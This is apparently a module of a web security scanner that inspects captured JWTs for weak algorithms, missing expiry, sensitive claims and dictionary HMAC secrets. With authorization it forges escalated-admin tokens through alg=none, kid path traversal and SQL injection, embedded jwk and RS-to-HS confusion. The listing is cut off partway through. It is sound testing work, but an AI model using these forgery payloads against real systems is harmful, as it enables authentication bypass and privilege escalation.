"""JWT inspection checks.

Passive analysis decodes tokens already present in operator-supplied auth
material, captured requests, response headers, and downloaded response bodies.
The only active probe is an authorized alg=none replay against a small set of
same-origin endpoints, graded VERIFIED only against rejected baselines.
Weak-secret checking is offline against a small built-in dictionary; this
module never brute-forces a server.
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
import math
import os
import re
import time
from datetime import datetime, timezone
from typing import Any, Dict, Iterable, List, Optional, Tuple
from urllib.parse import urlparse

import aiohttp

from ..localhost_resolver import lab_connector

from ..ledger import aiohttp_trace_configs
from ..models import Finding, ScanResult, Severity
from .base import BaseScanner, read_body_capped

_JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{2,}\.[A-Za-z0-9_-]*\b")
_MAX_TOKENS = 20
_MAX_ENDPOINTS = 8
_MAX_FILE_BYTES = 512_000
_SENSITIVE_CLAIMS = frozenset({
    "password", "passwd", "pwd", "secret", "api_key", "apikey", "access_token",
    "refresh_token", "ssn", "social_security", "credit_card", "card_number",
    "cvv", "private_key", "session_secret",
})
# Bounded offline dictionary of public, commonly-seen development defaults
# and their trivial mutations. This is deliberately NOT a password-cracking
# wordlist: a few thousand candidates, checked locally against a token the
# operator already captured. Forged tokens are never sent by this check.
_WEAK_SECRET_BASES = (
    "secret", "password", "123456", "12345678", "changeme", "default",
    "jwtsecret", "jwt-secret", "your-secret", "your_secret", "supersecret",
    "super-secret", "mysecret", "my-secret", "test", "testing", "dev",
    "development", "admin", "letmein", "qwerty", "abc123", "password123",
    "secret123", "jwt", "token", "auth", "key", "private", "s3cr3t",
    "P@ssw0rd", "secretkey", "secret-key", "signing-key", "signingkey",
    "hmac-secret", "shared-secret", "keyboard cat", "shhhhh", "hunter2",
    # Framework / tutorial defaults and generic app words.
    "flask-secret", "django-secret", "django-insecure", "express-secret",
    "node-secret", "rails-secret", "laravel-secret", "spring-secret",
    "myapp", "my-app", "app-secret", "application-secret", "api-secret",
    "auth-secret", "session-secret", "cookie-secret", "jwt-secret-key",
    "jwt_secret_key", "secret-key-123", "change-me", "change-me-please",
    "please-change-me", "replace-me", "insecure", "not-secure",
    "very-secret", "topsecret", "top-secret", "ultrasecret",
    "master-key", "masterkey", "encryption-key", "private-key",
    "public-key", "access-token", "refresh-token", "bearer", "oauth",
    "sso-secret", "client-secret", "server-secret", "backend-secret",
    "frontend-secret", "web-secret", "site-secret", "prod-secret",
    "production-secret", "staging-secret", "local-secret",
    "example", "sample", "demo", "placeholder", "todo", "fixme",
    "password1", "passw0rd", "p@ssword", "welcome", "welcome123",
    "monkey", "dragon", "football", "baseball", "sunshine", "iloveyou",
    "trustno1", "starwars", "whatever", "freedom", "hello", "world",
    "computer", "internet", "security", "secure", "random", "unknown",
    "none", "null", "undefined", "empty", "blank", "root", "user",
    "guest", "demo123", "test123", "admin123", "root123",
)
_WEAK_SECRET_SUFFIXES = (
    "", "1", "12", "123", "1234", "12345", "123456", "!", "!!", "@123",
    "-123", "_123", "2020", "2021", "2022", "2023", "2024", "2025", "2026",
    "-key", "_key", "-secret", "_secret", "key", "secret",
)
_WEAK_SECRET_PREFIXES = ("", "my-", "my_", "the-", "super-", "super_")
_MAX_DICTIONARY = 8192


def _build_weak_dictionary() -> Tuple[str, ...]:
    seen: Dict[str, None] = {}
    for base in _WEAK_SECRET_BASES:
        seen.setdefault(base, None)
    # Numeric / keyboard sequences people paste as HMAC keys (added before
    # mutations so the cap cannot starve them).
    for cand in ("0000", "1111", "1234", "4321", "123456789", "1234567890",
                 "0987654321", "qwerty123", "qwertyuiop", "asdfghjkl",
                 "zxcvbnm", "1q2w3e4r", "qazwsx", "abcd1234", "aaaaaa",
                 "000000", "111111", "123123", "112233", "121212"):
        seen.setdefault(cand, None)
    # Trivial mutations of the secret-shaped bases only, to stay bounded.
    for base in _WEAK_SECRET_BASES:
        if not any(k in base for k in ("secret", "key", "password", "token",
                                       "auth", "app", "jwt", "change")):
            continue
        for prefix in _WEAK_SECRET_PREFIXES:
            for suffix in _WEAK_SECRET_SUFFIXES:
                cand = f"{prefix}{base}{suffix}"
                if len(cand) <= 64:
                    seen.setdefault(cand, None)
                if len(seen) >= _MAX_DICTIONARY:
                    return tuple(seen)
    return tuple(seen)[:_MAX_DICTIONARY]


_WEAK_SECRETS = _build_weak_dictionary()


def weak_secret_dictionary_size() -> int:
    """Number of bounded offline dictionary candidates checked per token."""
    return len(_WEAK_SECRETS)


def _b64url_decode(segment: str) -> bytes:
    segment += "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(segment.encode("ascii"))


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def decode_jwt(token: str) -> Optional[Tuple[Dict[str, Any], Dict[str, Any], str]]:
    """Return (header, payload, signature_segment) or None if not a JWT."""
    parts = (token or "").strip().split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except Exception:
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    if "alg" not in header:
        return None
    return header, payload, parts[2]


def token_fingerprint(token: str) -> str:
    return hashlib.sha256(token.encode()).hexdigest()[:16]


def _redacted_claims(payload: Dict[str, Any]) -> Dict[str, Any]:
    out: Dict[str, Any] = {}
    for key, value in payload.items():
        if key.lower() in _SENSITIVE_CLAIMS:
            out[key] = "<redacted>"
        elif isinstance(value, str) and len(value) > 80:
            out[key] = value[:40] + "…<truncated>"
        else:
            out[key] = value
    return out


def _context_candidates(payload: Optional[Dict[str, Any]],
                        context: Iterable[str]) -> List[str]:
    """Derive bounded candidates from issuer/audience/hostname words.

    Signing keys are often the app or tenant name itself (or name+``-secret``),
    which a fixed dictionary cannot know. Only words already present in the
    captured token claims or the target hostname are used.
    """
    words: List[str] = []
    raw_values: List[str] = [str(c) for c in (context or ()) if c]
    if isinstance(payload, dict):
        for key in ("iss", "aud", "sub", "name", "app", "client_id"):
            val = payload.get(key)
            if isinstance(val, str) and val:
                raw_values.append(val)
            elif isinstance(val, (list, tuple)):
                raw_values.extend(str(v) for v in val if isinstance(v, str))
    for raw in raw_values:
        host = urlparse(raw).hostname if "://" in raw else ""
        pieces = [host] if host else []
        pieces.append(raw)
        for piece in pieces:
            for slug in re.findall(r"[A-Za-z0-9]+(?:[-_][A-Za-z0-9]+)*", piece):
                slug = slug.lower()
                if 2 <= len(slug) <= 40 and slug not in (
                        "https", "http", "www", "api", "com", "net", "org",
                        "io", "example", "local", "localhost"):
                    words.append(slug)
                    words.extend(p for p in re.split(r"[-_]", slug) if len(p) >= 3)
    out: Dict[str, None] = {}
    for word in words:
        for cand in (word, f"{word}-secret", f"{word}_secret",
                     f"{word}-key", f"{word}_key", f"secret-{word}",
                     f"{word}123", f"{word}-jwt-secret"):
            out.setdefault(cand, None)
            if len(out) >= 256:
                return list(out)
    return list(out)


def weak_secret_match(token: str, header: Dict[str, Any],
                      payload: Optional[Dict[str, Any]] = None,
                      context: Iterable[str] = ()) -> Optional[str]:
    """Offline dictionary verification for HMAC-signed tokens.

    Bounded (fixed dictionary + <=256 context-derived candidates), fully
    local: no forged token is ever sent to the target by this check.
    """
    alg = str(header.get("alg") or "").upper()
    digestmod = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
                 "HS512": hashlib.sha512}.get(alg)
    if digestmod is None:
        return None
    signing_input, _, signature = token.rpartition(".")
    if not signature:
        return None
    try:
        expected = _b64url_decode(signature)
    except Exception:
        return None
    candidates = list(_WEAK_SECRETS)
    for cand in _context_candidates(payload, context):
        if cand not in candidates:
            candidates.append(cand)
    for candidate in candidates:
        mac = hmac.new(candidate.encode(), signing_input.encode(), digestmod).digest()
        if hmac.compare_digest(mac, expected):
            return candidate
    return None


def _proof(request: Dict[str, Any], response: Dict[str, Any], delta: str,
           quote: str = "", captured: str = "") -> Dict[str, Any]:
    proof: Dict[str, Any] = {
        "validator": "jwt",
        "verified_at": datetime.now(timezone.utc).isoformat(),
        "request": request,
        "response": response,
        "observed_delta": delta,
    }
    if quote:
        proof["evidence_quote"] = quote
    if captured:
        proof["captured_response"] = {"body": captured[:4000]}
    return proof


# -- forgery helpers (kid / jwk / alg confusion) ---------------------------
# Pure-stdlib RSA: the VM has no cryptography package, and these probes
# only need one throwaway keypair + PKCS#1 v1.5 signing, plus PEM
# reconstruction of a published RSA public key for RS->HS confusion.

def _der_len(n: int) -> bytes:
    if n < 128:
        return bytes([n])
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def _der(tag: int, body: bytes) -> bytes:
    return bytes([tag]) + _der_len(len(body)) + body


def _der_int(x: int) -> bytes:
    raw = x.to_bytes(max(1, (x.bit_length() + 7) // 8), "big")
    if raw[0] & 0x80:
        raw = b"\x00" + raw
    return _der(0x02, raw)


def rsa_public_der(n: int, e: int) -> bytes:
    """SubjectPublicKeyInfo DER for an RSA public key."""
    rsa_pub = _der(0x30, _der_int(n) + _der_int(e))
    alg = _der(0x30, _der(0x06, bytes.fromhex("2a864886f70d010101"))
               + _der(0x05, b""))
    return _der(0x30, alg + _der(0x03, b"\x00" + rsa_pub))


def rsa_public_pem(n: int, e: int) -> str:
    """PEM encoding of an RSA public key (as JWKS consumers rebuild it)."""
    b64 = base64.b64encode(rsa_public_der(n, e)).decode()
    lines = "\n".join(b64[i:i + 64] for i in range(0, len(b64), 64))
    return f"-----BEGIN PUBLIC KEY-----\n{lines}\n-----END PUBLIC KEY-----\n"


def _sieve_primes(limit: int = 2000) -> Tuple[int, ...]:
    flags = [True] * (limit + 1)
    flags[0] = flags[1] = False
    for i in range(2, int(limit ** 0.5) + 1):
        if flags[i]:
            flags[i * i::i] = [False] * len(flags[i * i::i])
    return tuple(i for i, ok in enumerate(flags) if ok)


_SMALL_PRIMES = _sieve_primes()


def _is_probable_prime(n: int, rounds: int = 16) -> bool:
    if n < 2:
        return False
    for small in _SMALL_PRIMES:
        if n % small == 0:
            return n == small
    d, r = n - 1, 0
    while d % 2 == 0:
        d //= 2
        r += 1
    import secrets as _secrets
    for _ in range(rounds):
        a = 2 + _secrets.randbelow(n - 3)
        x = pow(a, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(r - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True


def _gen_rsa_keypair(bits: int = 2048) -> Tuple[int, int, int]:
    """Throwaway (n, e, d) for the embedded-jwk probe."""
    import secrets as _secrets
    e = 65537

    def prime() -> int:
        while True:
            cand = _secrets.randbits(bits // 2) | (1 << (bits // 2 - 1)) | 1
            if cand % e != 1 and _is_probable_prime(cand):
                return cand

    while True:
        p_, q_ = prime(), prime()
        if p_ == q_:
            continue
        phi = (p_ - 1) * (q_ - 1)
        try:
            d = pow(e, -1, phi)
        except ValueError:
            continue
        return p_ * q_, e, d


def _rs256_sign(signing_input: bytes, n: int, d: int) -> bytes:
    digest = hashlib.sha256(signing_input).digest()
    digest_info = bytes.fromhex("3031300d060960864801650304020105000420") + digest
    k = (n.bit_length() + 7) // 8
    em = (b"\x00\x01" + b"\xff" * (k - len(digest_info) - 3)
          + b"\x00" + digest_info)
    return pow(int.from_bytes(em, "big"), d, n).to_bytes(k, "big")


def _hs256_token(header: Dict[str, Any], payload: Dict[str, Any],
                 key: bytes) -> str:
    head = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    body = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(key, f"{head}.{body}".encode(), hashlib.sha256).digest()
    return f"{head}.{body}.{_b64url_encode(sig)}"


def _escalated_claims(payload: Dict[str, Any]) -> Dict[str, Any]:
    """Captured claims with privilege markers escalated (canary email).

    Forgery proof is stronger when the accepted token carries claims
    the operator never held: role=admin and a canary admin email, in
    both the top level and a nested ``data`` claim when present.
    """
    import secrets as _secrets
    canary = f"wr-admin-{_secrets.token_hex(4)}@example.invalid"
    out = json.loads(json.dumps(payload))
    for target in (out, out.get("data") if isinstance(out.get("data"), dict)
                   else None):
        if isinstance(target, dict):
            target["role"] = "admin"
            target["is_admin"] = True
            if "email" in target or target is out:
                target["email"] = canary
    out["_wr_canary"] = canary
    return out


class JWTScanner(BaseScanner):
    """Passive JWT analysis plus authorized alg=none replay."""

    @property
    def name(self) -> str:
        return "jwt"

    @property
    def description(self) -> str:
        return "Decodes captured JWTs; checks alg, expiry, sensitive claims, weak HMAC secrets offline, and authorized alg=none acceptance"

    def scan(self) -> ScanResult:
        start = time.time()
        tokens = self._collect_tokens()
        self._log(f"Inspecting {len(tokens)} distinct JWT(s)")
        for token, source, url in tokens:
            self._inspect(token, source, url)
        if tokens and getattr(self._settings, "authorized", False):
            try:
                self._run_coro_sync(self._probe_alg_none(tokens[0][0]))
            except Exception as exc:
                self._log(f"alg=none probe error: {exc}")
        elif tokens:
            self._log("alg=none replay skipped: authorized flag not set")
        return self._build_result(
            start, target=self._settings.url, tokens_inspected=len(tokens),
            authorized=bool(getattr(self._settings, "authorized", False)),
        )

    # -- collection -------------------------------------------------------
    def _collect_tokens(self) -> List[Tuple[str, str, str]]:
        found: Dict[str, Tuple[str, str, str]] = {}

        def add(text: Any, source: str, url: str = "") -> None:
            if not isinstance(text, str) or not text:
                return
            for match in _JWT_RE.findall(text):
                if match not in found and decode_jwt(match):
                    found[match] = (match, source, url or self._settings.url)
                if len(found) >= _MAX_TOKENS:
                    return

        s = self._settings
        for value, source in (
            (getattr(s, "auth_token", ""), "configured auth token"),
            (getattr(s, "identity_a_token", ""), "identity A token"),
            (getattr(s, "identity_b_token", ""), "identity B token"),
            (getattr(s, "auth_cookie", ""), "configured auth cookie"),
            (getattr(s, "custom_cookies", ""), "configured cookies"),
        ):
            add(value, source)
        for key, value in (getattr(s, "custom_headers", {}) or {}).items():
            add(value, f"configured header {key}")
        for req in getattr(self._report, "captured_requests", None) or []:
            if isinstance(req, dict):
                url = str(req.get("url") or "")
                add(url, "captured request URL", url)
                for key, value in (req.get("headers") or {}).items():
                    add(str(value), f"captured request header {key}", url)
                add(str(req.get("body") or ""), "captured request body", url)
                add(str(req.get("post_data") or ""), "captured request post_data", url)
                add(str(req.get("response_body") or ""), "captured response body", url)
                add(str(req.get("response_preview") or ""), "captured response preview", url)
        for f in getattr(self._report, "files", None) or []:
            url = getattr(f, "url", "") or ""
            for key, value in (getattr(f, "response_headers", {}) or {}).items():
                add(str(value), f"response header {key}", url)
            path = getattr(f, "local_path", "") or ""
            if path and os.path.isfile(path):
                try:
                    with open(path, "rb") as fh:
                        add(fh.read(_MAX_FILE_BYTES).decode("utf-8", "ignore"),
                            "response body", url)
                except OSError:
                    pass
            if len(found) >= _MAX_TOKENS:
                break
        return list(found.values())[:_MAX_TOKENS]

    # -- passive inspection ----------------------------------------------
    def _inspect(self, token: str, source: str, url: str) -> None:
        decoded = decode_jwt(token)
        if not decoded:
            return
        header, payload, signature = decoded
        fp = token_fingerprint(token)
        alg = str(header.get("alg") or "")
        captured = json.dumps(
            {"header": header, "payload": _redacted_claims(payload)},
            sort_keys=True,
        )
        base_meta = {
            "token_fingerprint": fp, "source": source, "alg": alg,
            "claims": sorted(payload.keys()),
        }

        def finding(sev, title, desc, confidence, quote, extra=None):
            meta = dict(base_meta)
            meta.update(extra or {})
            meta["proof"] = _proof(
                {"source": source, "token_fingerprint": fp},
                {"header": header, "claim_names": sorted(payload.keys())},
                desc, quote=quote, captured=captured,
            )
            meta["proof_attached"] = True
            meta["evidence_quote"] = quote
            self._add_finding(Finding(
                severity=sev, category="jwt", title=title, description=desc,
                evidence=quote, url=url, confidence=confidence,
                remediation="Use a strong asymmetric or long random HMAC key, short expiry, and keep secrets out of token claims.",
                metadata=meta,
            ))

        if alg.lower() == "none":
            finding(Severity.HIGH, "JWT Uses alg=none",
                    f"Captured token from {source} declares alg=none and carries no signature.",
                    "LIKELY", '"alg": "none"' if '"alg": "none"' in captured else alg)
        elif not signature:
            finding(Severity.HIGH, "JWT Missing Signature",
                    f"Captured token from {source} has an empty signature segment.",
                    "LIKELY", alg)

        host = urlparse(url or "").hostname or urlparse(
            getattr(self._settings, "url", "") or "").hostname or ""
        weak = weak_secret_match(token, header, payload=payload,
                                 context=[host] if host else [])
        if weak is not None:
            # Negative control: a wrong secret must not reproduce the
            # signature (guards against a broken comparison oracle).
            wrong = "wr-wrong-secret-control-zz9"
            digestmod = {"HS256": hashlib.sha256,
                         "HS384": hashlib.sha384,
                         "HS512": hashlib.sha512}[
                             str(header.get("alg") or "").upper()]
            signing_input, _, signature = token.rpartition(".")
            control_silent = not hmac.compare_digest(
                hmac.new(wrong.encode(), signing_input.encode(),
                         digestmod).digest(),
                _b64url_decode(signature))
            finding(
                Severity.CRITICAL, "JWT Signed With Weak Dictionary Secret",
                "Offline bounded-dictionary verification reproduced the token "
                "signature locally (no forged token was sent); anyone can "
                "forge tokens with the same well-known secret.",
                "VERIFIED" if control_silent else "LIKELY", alg,
                {"weak_secret_dictionary_entry": weak,
                 "offline_dictionary_size": len(_WEAK_SECRETS),
                 "negative_control": {
                     "kind": "wrong_secret",
                     "status": "silent" if control_silent else "fired",
                     "signal_present": not control_silent}},
            )

        if "exp" not in payload:
            finding(Severity.MEDIUM, "JWT Missing Expiry (exp)",
                    f"Captured token from {source} has no exp claim, so it may never expire.",
                    "LIKELY", alg)
        else:
            try:
                raw_exp = payload["exp"]
                raw_iat = payload.get("iat")
                if isinstance(raw_exp, bool):
                    raise ValueError("bool exp")
                exp = float(raw_exp)
                if not math.isfinite(exp) or exp < 0 or exp > 32503680000:
                    raise ValueError("out-of-range exp")
                if raw_iat is None or isinstance(raw_iat, bool):
                    iat = 0.0
                else:
                    iat = float(raw_iat)
                    if not math.isfinite(iat) or iat < 0 or iat > 32503680000:
                        iat = 0.0
                if exp < time.time():
                    finding(Severity.LOW, "JWT Already Expired",
                            "Captured token exp is in the past; if the server still accepts it, expiry is not enforced.",
                            "POSSIBLE", '"exp"')
                elif iat and exp - iat > 30 * 86400:
                    finding(Severity.LOW, "JWT Long-Lived Token",
                            f"Token lifetime is {(exp - iat) / 86400:.0f} days, widening the replay window if leaked.",
                            "POSSIBLE", '"exp"')
            except (TypeError, ValueError, OverflowError):
                finding(Severity.LOW, "JWT Malformed exp Claim",
                        "exp claim is not a numeric timestamp.", "POSSIBLE", '"exp"')

        sensitive = sorted(k for k in payload if k.lower() in _SENSITIVE_CLAIMS)
        if sensitive:
            finding(Severity.HIGH, "JWT Contains Sensitive Claims",
                    "Token payload carries sensitive claim names (values redacted): "
                    + ", ".join(sensitive) + ". JWT payloads are only base64-encoded.",
                    "LIKELY", f'"{sensitive[0]}"',
                    {"sensitive_claims": sensitive})

        if "://" in url and _JWT_RE.search(url.split("?", 1)[-1] if "?" in url else ""):
            finding(Severity.MEDIUM, "JWT Transmitted In URL",
                    "Token appears in a URL query string, where it leaks via logs, history, and referrers.",
                    "LIKELY", alg)

        # Embedded JWK header parameter (CVE-2018-0114 class)
        if isinstance(header.get("jwk"), dict):
            finding(Severity.HIGH, "JWT Header Contains Embedded jwk Key",
                    "Token header embeds a JSON Web Key (jwk). Servers that verify tokens "
                    "using the embedded key allow arbitrary token forgery.",
                    "LIKELY", '"jwk"', {"cwe": "CWE-347"})

        # Untrusted remote key URL headers (jku / x5u)
        target_host = (urlparse(self._settings.url or "").hostname or "").lower()
        for url_hdr in ("jku", "x5u"):
            raw_hdr_url = header.get(url_hdr)
            if isinstance(raw_hdr_url, str) and raw_hdr_url.strip():
                up = urlparse(raw_hdr_url.strip())
                hdr_host = (up.hostname or "").lower()
                insecure_scheme = up.scheme.lower() == "http" and hdr_host not in ("localhost", "127.0.0.1", "::1")
                external_host = bool(target_host and hdr_host and hdr_host != target_host)
                if insecure_scheme or external_host or up.scheme.lower() not in ("http", "https"):
                    reason = "plain HTTP" if insecure_scheme else (
                        f"external host '{hdr_host}'" if external_host else f"unexpected scheme '{up.scheme}'"
                    )
                    finding(
                        Severity.HIGH,
                        f"JWT Header Uses Untrusted {url_hdr} URL",
                        f"Token header declares {url_hdr} pointing to {reason}, enabling key spoofing or SSRF if fetched unvalidated.",
                        "LIKELY", f'"{url_hdr}"',
                        {"cwe": "CWE-347", "header_url_host": hdr_host},
                    )

        # Suspicious kid header parameter (path traversal / SQLi)
        kid_val = header.get("kid")
        if isinstance(kid_val, str) and kid_val:
            if re.search(r"(?:\.\.[/\\]|^/dev/null|^/etc/|\x00)", kid_val, re.IGNORECASE):
                finding(
                    Severity.HIGH,
                    "JWT Header kid Contains Path Traversal Pattern",
                    "Token kid header contains path traversal or sensitive system path characters; "
                    "if used in filesystem key lookup, attackers can force verification against a known file.",
                    "LIKELY", '"kid"', {"cwe": "CWE-22"},
                )
            elif re.search(r"(?:['\"`;]|--|/\*|\b(?:union|select)\b)", kid_val, re.IGNORECASE):
                finding(
                    Severity.HIGH,
                    "JWT Header kid Contains SQL Injection Pattern",
                    "Token kid header contains SQL metacharacters; if concatenated into a key-lookup query, "
                    "attackers may supply an arbitrary signing key.",
                    "LIKELY", '"kid"', {"cwe": "CWE-89"},
                )

    # -- active forgery replay (authorized only) ------------------------
    def _candidate_endpoints(
            self, payload: Optional[Dict[str, Any]] = None) -> List[str]:
        target = self._settings.url or ""
        parsed = urlparse(target)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            return []
        origin = f"{parsed.scheme}://{parsed.netloc}"
        # Priority tiers: identity-echo endpoints first (escalated
        # claims visible), then other authenticated resources.
        tiers: List[List[str]] = [[], [], []]
        seen = set()

        def add(url: str, tier: int = 2) -> None:
            p = urlparse(url or "")
            if p.scheme in ("http", "https") and p.netloc == parsed.netloc \
                    and "{" not in url and ":" not in p.path.replace("://", ""):
                clean = url.split("#")[0].split("?")[0]
                if clean not in seen:
                    seen.add(clean)
                    tiers[tier].append(clean)

        # Cart/basket id from the operator's own token claims lets a
        # discovered templated basket/cart endpoint become concrete.
        cart_id = None
        for key in ("bid", "basket_id", "basketId", "cart_id", "cartId"):
            value = (payload or {}).get(key)
            if isinstance(value, (int, str)) and str(value).isdigit():
                cart_id = str(value)
                break
        if self._recon is not None:
            for sr in getattr(self._recon, "scan_results", []) or []:
                for f in getattr(sr, "findings", []) or []:
                    url = getattr(f, "url", "") or ""
                    path = urlparse(url).path.lower()
                    if "{" in url or "/:" in url:
                        if cart_id and any(k in path for k in
                                           ("basket", "cart")) \
                                and "coupon" not in path \
                                and "checkout" not in path:
                            concrete = re.sub(
                                r"\{[^}]+\}|:[A-Za-z_]\w*",
                                cart_id, url, count=1)
                            add(concrete, tier=1)
                        continue
                    if any(k in path for k in
                           ("whoami", "/me", "profile", "account",
                            "authentication", "session")):
                        add(url, tier=0)
                    elif any(k in path for k in
                             ("basket", "cart", "order", "admin",
                              "/user", "/users")):
                        add(url, tier=1)
        for req in getattr(self._report, "captured_requests", None) or []:
            if isinstance(req, dict):
                add(str(req.get("url") or ""))
        for page in getattr(self._report, "pages", None) or []:
            if any(k in page.lower() for k in ("api", "admin", "profile", "account", "/me")):
                add(page)
        for path in ("/api/me", "/api/profile", "/api/account",
                     "/api/admin", "/whoami", "/api/whoami",
                     "/users/me", "/api/users/me"):
            add(origin + path, tier=1)
        add(target)
        return (tiers[0] + tiers[1] + tiers[2])[:_MAX_ENDPOINTS]

    async def _fetch_jwks_keys(self, session, origin: str,
                               headers: Dict[str, str]) -> List[Tuple[int, int]]:
        """RSA (n, e) pairs from same-origin JWKS discovery documents."""
        urls = [origin + "/.well-known/openid-configuration"]
        keys: List[Tuple[int, int]] = []
        seen_urls = set()
        queue = list(urls)
        while queue and len(seen_urls) < 4:
            url = queue.pop(0)
            if url in seen_urls:
                continue
            seen_urls.add(url)
            try:
                async with session.get(url, headers=headers,
                                       proxy=self._get_proxy(),
                                       allow_redirects=False) as resp:
                    if resp.status != 200:
                        continue
                    raw = await read_body_capped(resp, 65536)
                    doc = json.loads(raw.decode("utf-8", "replace"))
            except Exception:
                continue
            if not isinstance(doc, dict):
                continue
            jwks_uri = doc.get("jwks_uri")
            if isinstance(jwks_uri, str) and jwks_uri:
                p = urlparse(jwks_uri)
                if p.netloc == urlparse(origin).netloc:
                    queue.append(jwks_uri)
            for key in doc.get("keys") or []:
                if not isinstance(key, dict) or key.get("kty") != "RSA":
                    continue
                try:
                    n = int.from_bytes(_b64url_decode(str(key["n"])), "big")
                    e = int.from_bytes(_b64url_decode(str(key["e"])), "big")
                except Exception:
                    continue
                if n > 0 and e > 0:
                    keys.append((n, e))
        if not keys:
            for path in ("/.well-known/jwks.json", "/jwks.json"):
                queue.append(origin + path)
            while queue and len(seen_urls) < 6 and not keys:
                url = queue.pop(0)
                if url in seen_urls:
                    continue
                seen_urls.add(url)
                try:
                    async with session.get(url, headers=headers,
                                           proxy=self._get_proxy(),
                                           allow_redirects=False) as resp:
                        if resp.status != 200:
                            continue
                        raw = await read_body_capped(resp, 65536)
                        doc = json.loads(raw.decode("utf-8", "replace"))
                except Exception:
                    continue
                for key in (doc.get("keys") or []) if isinstance(doc, dict) else []:
                    if isinstance(key, dict) and key.get("kty") == "RSA":
                        try:
                            keys.append((
                                int.from_bytes(_b64url_decode(str(key["n"])), "big"),
                                int.from_bytes(_b64url_decode(str(key["e"])), "big")))
                        except Exception:
                            pass
        return keys[:3]

    async def _fetch_public_pems(self, session, origin: str,
                                 headers: Dict[str, str]) -> List[str]:
        """Exposed RSA public-key PEMs at well-known key paths.

        Many RS256 apps publish no JWKS but serve the public key as
        a static file; that exact PEM text is the HMAC secret in an
        RS->HS confusion. Only bodies that actually look like a PEM
        public key are used.
        """
        pems: List[str] = []
        for path in ("/encryptionkeys/jwt.pub", "/.well-known/jwt.pub",
                     "/jwt.pub", "/public.key", "/keys/jwt.pub",
                     "/api/jwt.pub", "/.well-known/public.key"):
            try:
                async with session.get(
                        origin + path, headers=headers,
                        proxy=self._get_proxy(),
                        allow_redirects=False) as resp:
                    if resp.status != 200:
                        continue
                    raw = await read_body_capped(resp, 16384)
                    text = raw.decode("utf-8", "replace")
            except Exception:
                continue
            if "-----BEGIN" in text and "PUBLIC KEY-----" in text \
                    and text not in pems:
                pems.append(text)
            if len(pems) >= 2:
                break
        return pems

    def _forgery_variants(self, token: str, header: Dict[str, Any],
                          payload: Dict[str, Any],
                          jwks_keys: List[Tuple[int, int]],
                          pem_keys: Optional[List[str]] = None,
                          ) -> Tuple[List[Tuple[str, str, str]], str]:
        """(check_id, title, forged_token) per forgery class + canary."""
        import secrets as _secrets
        escalated = _escalated_claims(payload)
        canary = str(escalated.pop("_wr_canary", "") or "")
        variants: List[Tuple[str, str, str]] = []

        def unsigned(alg_value: str) -> str:
            head = _b64url_encode(json.dumps(
                {"alg": alg_value, "typ": "JWT"},
                separators=(",", ":")).encode())
            body = _b64url_encode(json.dumps(
                escalated, separators=(",", ":")).encode())
            return f"{head}.{body}."

        variants.append(("jwt_alg_none_escalated",
                         "JWT alg=none Token Accepted",
                         unsigned("none")))
        variants.append(("jwt_alg_none_case_variant",
                         "JWT alg=None Case-Variant Token Accepted",
                         unsigned("None")))
        orig_alg = str(header.get("alg") or "")
        parts = token.strip().split(".")
        if len(parts) == 3 and orig_alg.lower() != "none":
            esc_body = _b64url_encode(json.dumps(
                escalated, separators=(",", ":")).encode())
            variants.append(("jwt_empty_signature",
                             "JWT Empty Signature Accepted (Signature Stripped)",
                             f"{parts[0]}.{esc_body}."))
        # kid path traversal to an empty file -> empty HMAC key.
        variants.append(("jwt_kid_dev_null",
                         "JWT kid Path Traversal (/dev/null Empty Key) Accepted",
                         _hs256_token(
                             {"alg": "HS256", "typ": "JWT",
                              "kid": "../../dev/null"}, escalated, b"")))
        # kid SQL injection -> attacker-chosen key from UNION SELECT.
        sqli_key = "wr" + _secrets.token_hex(6)
        variants.append(("jwt_kid_sqli",
                         "JWT kid SQL Injection (UNION SELECT Key) Accepted",
                         _hs256_token(
                             {"alg": "HS256", "typ": "JWT",
                              "kid": f"' UNION SELECT '{sqli_key}'--"},
                             escalated, sqli_key.encode())))
        # Embedded jwk: self-signed with a throwaway RSA keypair.
        try:
            n, e, d = _gen_rsa_keypair()
            jwk = {"kty": "RSA",
                   "n": _b64url_encode(
                       n.to_bytes((n.bit_length() + 7) // 8, "big")),
                   "e": _b64url_encode(
                       e.to_bytes((e.bit_length() + 7) // 8, "big"))}
            head = _b64url_encode(json.dumps(
                {"alg": "RS256", "typ": "JWT", "jwk": jwk},
                separators=(",", ":")).encode())
            body = _b64url_encode(json.dumps(
                escalated, separators=(",", ":")).encode())
            sig = _rs256_sign(f"{head}.{body}".encode(), n, d)
            variants.append(("jwt_embedded_jwk",
                             "JWT Embedded jwk Self-Signed Token Accepted",
                             f"{head}.{body}.{_b64url_encode(sig)}"))
        except Exception as exc:
            self._log(f"embedded-jwk variant unavailable: {exc}")
        # kid null/empty: key lookup collapses to an empty HMAC key.
        for kid_value in (None, ""):
            variants.append((
                "jwt_kid_null",
                "JWT kid Null/Empty (Empty-Key HMAC) Accepted",
                _hs256_token({"alg": "HS256", "typ": "JWT",
                              "kid": kid_value}, escalated, b"")))
        # RS->HS alg confusion: public key as HMAC secret, from JWKS
        # reconstruction and/or an exposed public-key PEM file.
        if orig_alg.upper().startswith(("RS", "ES", "PS")):
            key_variants: List[bytes] = []
            for n, e in jwks_keys:
                pem = rsa_public_pem(n, e)
                key_variants.extend((pem.encode(),
                                     pem.rstrip("\n").encode(),
                                     rsa_public_der(n, e)))
            for pem in pem_keys or []:
                key_variants.extend((
                    pem.encode(), pem.rstrip("\n").encode(),
                    pem.strip().encode(),
                    pem.replace("\n", "\r\n").encode()))
            for key_bytes in dict.fromkeys(key_variants):
